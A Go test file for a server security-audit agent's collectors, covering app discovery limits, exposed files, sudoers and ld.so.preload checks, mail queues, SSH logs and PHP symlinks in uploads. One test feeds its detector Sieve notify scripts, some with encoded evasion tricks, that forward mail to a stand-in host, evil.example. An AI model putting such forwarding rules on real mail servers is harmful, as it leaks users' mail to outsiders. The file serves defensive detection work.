package collectors

import (
	"context"
	"errors"
	"fmt"
	"io/fs"
	"path"
	"strings"
	"syscall"
	"testing"
	"testing/fstest"
	"time"

	"agent/internal/collect"
	"agent/internal/deps"
	"agent/internal/probe"
	"agent/internal/runner"
)

func TestASiteWithTooManyApplicationsHidesNoOther(t *testing.T) {
	m := fstest.MapFS{"var/www/vhosts/b.test/httpdocs/artisan": {}, "var/www/vhosts/b.test/httpdocs/composer.json": {Data: []byte("laravel/framework")}}
	for i := range maxSiteApps + 5 {
		dir := fmt.Sprintf("var/www/vhosts/a.test/app%d/", i)
		m[dir+"artisan"], m[dir+"composer.json"] = &fstest.MapFile{}, &fstest.MapFile{Data: []byte("laravel/framework")}
	}
	apps, cut, ok := findLaravel(context.Background(), m)
	if !ok || len(apps) != maxSiteApps+1 || fmt.Sprint(cut) != "[a.test]" {
		t.Fatalf("%d applications, cut %v, %v", len(apps), cut, ok)
	}
}

func TestThePackagesOfOneSiteAreBounded(t *testing.T) {
	list := func(n int) deps.Result {
		return deps.Result{Status: deps.StatusOK, Ecosystem: "npm", Packages: make([]deps.Package, n)}
	}
	b := packageBudget{used: map[string]int{}}
	var got []any
	for _, site := range []string{"a", "a", "a", "b"} {
		app := map[string]any{}
		b.put(app, site, list(4000))
		got = append(got, app["deps"].(map[string]any)["status"])
	}
	if fmt.Sprint(got) != "[ok ok too_large ok]" {
		t.Fatalf("%v", got)
	}
	// A customer with many folders, first in the order, leaves room for the others.
	b, apps := packageBudget{used: map[string]int{}}, []map[string]any{}
	for i := range 9 {
		app := map[string]any{}
		b.put(app, fmt.Sprint(i), list(map[bool]int{true: maxSitePackages, false: 500}[i < 7]))
		apps = append(apps, app)
	}
	for i, app := range apps[7:] {
		if app["deps"].(map[string]any)["status"] != deps.StatusOK {
			t.Errorf("site %d lost its packages", i+7)
		}
	}
	if b.all > maxAllPackages {
		t.Errorf("%d packages", b.all)
	}
}

// hangingProbe never answers for the domains of one customer.
type hangingProbe struct{ probe.Fake }

func (p hangingProbe) Get(ctx context.Context, _, host, _ string) (probe.Response, error) {
	if strings.HasPrefix(host, "slow") {
		<-ctx.Done()
		return probe.Response{}, ctx.Err()
	}
	return probe.Response{Code: 404}, nil
}

func TestACustomerWithManySlowSitesTakesNoTimeFromTheOthers(t *testing.T) {
	if got := fmt.Sprint(inTurn([]string{"a", "a", "a", "d", "b"})); got != "[0 3 4 1 2]" {
		t.Fatal(got)
	}
	defer func(a, b time.Duration) { appsBudget, appSiteBudget = a, b }(appsBudget, appSiteBudget)
	appsBudget, appSiteBudget = 400*time.Millisecond, 40*time.Millisecond
	var p appProbes
	add := func(dom, folder string) map[string]any {
		app := map[string]any{}
		p.add(app, hostedSite{root: "var/www/vhosts/" + folder + "/" + dom, ip: "192.0.2.1"}, dom, nil, nil)
		return app
	}
	first := add("v1.test", "v.test")
	for i := range 40 {
		add(fmt.Sprintf("slow%d.test", i), "a.test")
	}
	second, third := add("v2.test", "v.test"), add("v3.test", "v.test")
	d := collect.Deps{Probe: hangingProbe{}}
	if p.run(context.Background(), d) {
		t.Error("the sites left out must be said")
	}
	for i, app := range []map[string]any{first, second, third} {
		if app["exposed_files"].([]any) == nil {
			t.Errorf("site %d of the other customer was not looked at", i+1)
		}
	}
}

func TestTheWorstDomainOfAnApplicationIsTold(t *testing.T) {
	files := []any{"/.env"}
	for _, c := range []struct {
		out  [][]any
		want string
	}{
		{[][]any{files, {}}, "0 [/.env]"}, {[][]any{{}, files}, "1 [/.env]"}, {[][]any{files, nil}, "0 [/.env]"}, {[][]any{nil, {}}, "0 []"}, {[][]any{{}, nil}, "1 []"},
	} {
		app := map[string]any{}
		for i, out := range c.out {
			appProbe{app: app, facts: map[string]any{"domain": i}}.keep(out)
		}
		if got := fmt.Sprint(app["domain"], " ", app["exposed_files"]); got != c.want {
			t.Errorf("%v: %s, want %s", c.out, got, c.want)
		}
	}
}

func TestADomainThatServesTheWholeFolderIsTold(t *testing.T) {
	type shown struct {
		out  []any
		root bool
	}
	none, files := []any{}, []any{"/.env"}
	for _, c := range []struct {
		a, b shown
		want string
	}{
		{shown{nil, true}, shown{none, false}, "1 false [] true"},   // still unknown
		{shown{none, false}, shown{nil, true}, "0 false [] true"},   // in either order
		{shown{none, false}, shown{none, true}, "0 false [] false"}, // nothing found on both
		{shown{files, true}, shown{none, false}, "0 true [/.env] false"},
		{shown{[]any{"/a"}, true}, shown{files, false}, "1 false [/.env] false"}, // the files of the domain told
	} {
		app := map[string]any{}
		for i, s := range []shown{c.a, c.b} {
			appProbe{app: app, facts: map[string]any{"domain": i, "public_root_ok": s.root}}.keep(s.out)
		}
		out := app["exposed_files"].([]any)
		if got := fmt.Sprint(app["domain"], " ", app["public_root_ok"], " ", out, " ", out == nil); got != c.want {
			t.Errorf("%v: %s, want %s", c, got, c.want)
		}
	}
}

func TestALongTextOfASiteIsHidden(t *testing.T) {
	if siteText("path", strings.Repeat("[", 5000)) != hiddenText || siteText("path", "blog") != "blog" {
		t.Fatal("a long text takes the room of the others")
	}
}

func TestFairShare(t *testing.T) {
	for _, c := range []struct {
		left time.Duration
		n    int
		want time.Duration
	}{{5 * time.Minute, 2, 30 * time.Second}, {5 * time.Minute, 30, 10 * time.Second}, {5 * time.Minute, 500, 8 * time.Second}, {0, 0, 8 * time.Second}} {
		if got := fairShare(c.left, c.n, 30*time.Second); got != c.want {
			t.Errorf("%s for %d: %s, want %s", c.left, c.n, got, c.want)
		}
	}
}

func TestTheFirstSitesAreExaminedOnAVeryLargeServer(t *testing.T) {
	var list strings.Builder
	for i := range maxExposureSites + 2 {
		fmt.Fprintf(&list, "s%d.test\n", i)
	}
	info := lab(t, "site-info_lab-wp.test")
	d := collect.Deps{FS: fstest.MapFS{"usr/sbin/plesk": file("")}, Probe: probe.Fake{}, Run: runnerFunc(func(_ context.Context, id string, _ ...string) (runner.Result, error) {
		return runner.Result{Stdout: map[string][]byte{"domains": []byte(list.String()), "site-info": info}[id]}, nil
	})}
	f, err := Exposure{}.Collect(context.Background(), d)
	if err != nil {
		t.Fatal(err)
	}
	n := map[any]int{}
	for _, s := range f["sites"].([]any) {
		n[s.(map[string]any)["status"]]++
	}
	if n["ok"] != maxExposureSites || n["skipped"] != 2 {
		t.Fatalf("%v", n)
	}
}

func TestAPreloadThatCannotBeReadIsNotZero(t *testing.T) {
	link := &fstest.MapFile{Mode: fs.ModeSymlink, Data: []byte("/root/x")}
	if _, ok := preloadEntries(fstest.MapFS{"etc/ld.so.preload": link}); ok {
		t.Error("a link reads as nothing")
	}
	if n, ok := preloadEntries(fstest.MapFS{"etc/x": {}}); !ok || n != 0 {
		t.Error("no file is zero")
	}
	f, err := Hardening{}.Collect(context.Background(), collect.Deps{FS: fstest.MapFS{"etc/ld.so.preload": link}, Run: runner.NewFake(nil)})
	var p *collect.PartialError
	if _, ok := f["ld_preload_entries"]; ok || !errors.As(err, &p) || !strings.Contains(fmt.Sprint(p.Notes), "ld.so.preload") {
		t.Errorf("%v, %v", f["ld_preload_entries"], err)
	}
}

func TestASudoRuleThatCannotBeReadIsNotZero(t *testing.T) {
	m := fstest.MapFS{"etc/sudoers": {Data: []byte("root ALL=(ALL) ALL\n")}, "etc/sudoers.d/x": {Mode: fs.ModeSymlink, Data: []byte("/nowhere"), Sys: &syscall.Stat_t{}}}
	if _, ok := sudoNopasswdAll(m); ok {
		t.Error("an unread file reads as no rule")
	}
	m["nowhere"] = &fstest.MapFile{Data: []byte("bob ALL=(ALL) NOPASSWD: ALL\n")}
	if n, ok := sudoNopasswdAll(m); !ok || n != 1 {
		t.Errorf("sudo follows the link: %d %v", n, ok)
	}
}

func TestOnlyThePackageOfPleskExcusesItsProgram(t *testing.T) {
	const own = "/usr/lib/plesk-9.0/suexec/psa-suexec"
	m := fstest.MapFS{"usr/bin/dpkg": {}, "usr/lib/apache2/suexec": {Data: []byte("x")}, own[1:]: {Data: []byte("x")}}
	for owner, want := range map[string]int{"plesk-web-hosting: " + own + "\n": 0, "": 1, "other: " + own + "\n": 1} {
		res := map[string]runner.Result{"dpkg-verify": {Stdout: []byte("??5??????   /usr/lib/apache2/suexec\n")}, "dpkg-owner": {Stdout: []byte(owner)}}
		f := packageFacts(context.Background(), collect.Deps{FS: m, Run: runnerFunc(func(_ context.Context, id string, _ ...string) (runner.Result, error) { return res[id], nil })})
		if f["altered_system"] != want {
			t.Errorf("%q: %v", owner, f)
		}
	}
}

func TestAVeryLargeQueueIsStillReported(t *testing.T) {
	d := labDeps(t)
	base := d.Run
	d.Run = runnerFunc(func(ctx context.Context, id string, args ...string) (runner.Result, error) {
		if id == "mail-queue" {
			return runner.Result{Stdout: []byte("{\"arrival_time\":1}\n{\"arrival_time\":1}\n{\"arriv"), Truncated: true}, nil
		}
		return base.Run(ctx, id, args...)
	})
	f, _ := Mail{}.Collect(context.Background(), d)
	if q, _ := f["queue"].(map[string]any); q["total"] != 2 || q["at_least"] != true {
		t.Fatalf("queue = %v", f["queue"])
	}
}

func TestSieveNotifySendsTheMailOutside(t *testing.T) {
	for script, want := range map[string]string{
		`notify :message "${text}" "mailto:x@evil.example";`:                      "[evil.example] true",
		`notify "MAILTO:a%40evil.example,b@c.example?to=d@e.example";`:            "[evil.example c.example e.example] true",
		`notify "xmpp:x@evil.example";`:                                           "[] true",
		`notify :method "mailto" :options "x@evil.example";`:                      "[] false",
		`notify "mailto:me@local.example?%63c=x@evil.example";`:                   "[local.example evil.example] true",
		`notify "mailto:me@local.example?%zz=x@evil.example";`:                    "[] false",
		`notify :method "mailto" :options "x@evil.example" :message "New: mail";`: "[] false",
		`notify :importance "1" :options ["a","b"] "mailto:x@evil.example";`:      "[evil.example] true",
		`require ["enotify"]; keep;`:                                              "[] true",
		`notify "mailto:${who}";`:                                                 "[] false",
	} {
		if d, ok := sieveRedirects(script); fmt.Sprint(d, " ", ok) != want && fmt.Sprintf("%v %v", d, ok) != want {
			t.Errorf("%s: %v %v, want %s", script, d, ok, want)
		}
	}
}

func TestTheRepairSummaryIsTheLastLine(t *testing.T) {
	out := "Error in /x/Error messages: 0; Warnings: 0;\nError messages: 0; Warnings: 0\n [ERROR]\n\nError messages: 3; Warnings: 1; Errors resolved: 0\n"
	if e, w, ok := parseRepairSummary([]byte(out)); !ok || e != 3 || w != 1 {
		t.Fatalf("%d %d %v", e, w, ok)
	}
}

func TestPasswordsTypedThroughPAMCount(t *testing.T) {
	failed, _, typed, keys := parseSSHJournal([]byte("Failed keyboard-interactive/pam for root from 192.0.2.1 port 22 ssh2\n" +
		"Accepted keyboard-interactive/pam for bob from 192.0.2.1 port 22 ssh2\nFailed publickey for bob from 192.0.2.1 port 22 ssh2\n"))
	if failed != 1 || typed != 1 || keys != 0 {
		t.Fatalf("%d %d %d", failed, typed, keys)
	}
}

func TestTheJobOfOnePersonIsNotTheBackupOfTheServer(t *testing.T) {
	job := &fstest.MapFile{Data: []byte("0 1 * * * /home/x/backup.sh\n")}
	for user, want := range map[string][2]bool{"root": {true, true}, "bob": {false, false}} {
		if found, sure := backupScheduled(fstest.MapFS{"var/spool/cron/crontabs/" + user: job}); found != want[0] || sure != want[1] {
			t.Errorf("%s: %v %v", user, found, sure)
		}
	}
}

func TestAFullLogOfOneSiteHidesNoOther(t *testing.T) {
	defer func(n int64) { maxLogTotal = n }(maxLogTotal)
	maxLogTotal = 1 << 20
	now := time.Now()
	line := now.Format("2006/01/02 15:04:05") + " [error] 1#1: *1 client intended to send too large body: 9 bytes\n"
	m := fstest.MapFS{"var/log/nginx/error.log": {Data: []byte(line)}}
	for _, s := range []string{"a.test", "b.test"} {
		m[path.Join(vhostLogs, s, "logs/error_log")] = &fstest.MapFile{Data: []byte(line)}
	}
	m[path.Join(vhostLogs, "a.test/logs/error_log")].Data = []byte(strings.Repeat("x\n", 1<<20))
	f, err := Logs{}.Collect(context.Background(), collect.Deps{FS: m})
	if err != nil || len(f["errors"].([]any)) != 2 {
		t.Fatalf("%v %v", f, err)
	}
}

func TestLinksInTheUploadsAreSaid(t *testing.T) {
	const up = "var/www/vhosts/a.test/httpdocs/wp-content/uploads/"
	link := func(to string) *fstest.MapFile { return &fstest.MapFile{Mode: fs.ModeSymlink, Data: []byte(to)} }
	for name, c := range map[string]struct {
		at, to       string
		php, unknown int
	}{"a PHP file": {"x.php", "../notes.txt", 1, 0}, "a folder": {"x", "../other", 0, 1}, "an image": {"x.png", "../notes.txt", 0, 0}} {
		m := fstest.MapFS{up + "a.png": {}, up + "../notes.txt": {}, path.Join(up, "../other/z"): {}, path.Join(up, "../notes.txt"): {}, up + c.at: link(c.to)}
		delete(m, up+"../notes.txt")
		if n, unknown, ok := phpInUploads(context.Background(), m, "/var/www/vhosts/a.test/httpdocs"); !ok || n != c.php || unknown != c.unknown {
			t.Errorf("%s: %d %d %v", name, n, unknown, ok)
		}
	}
}
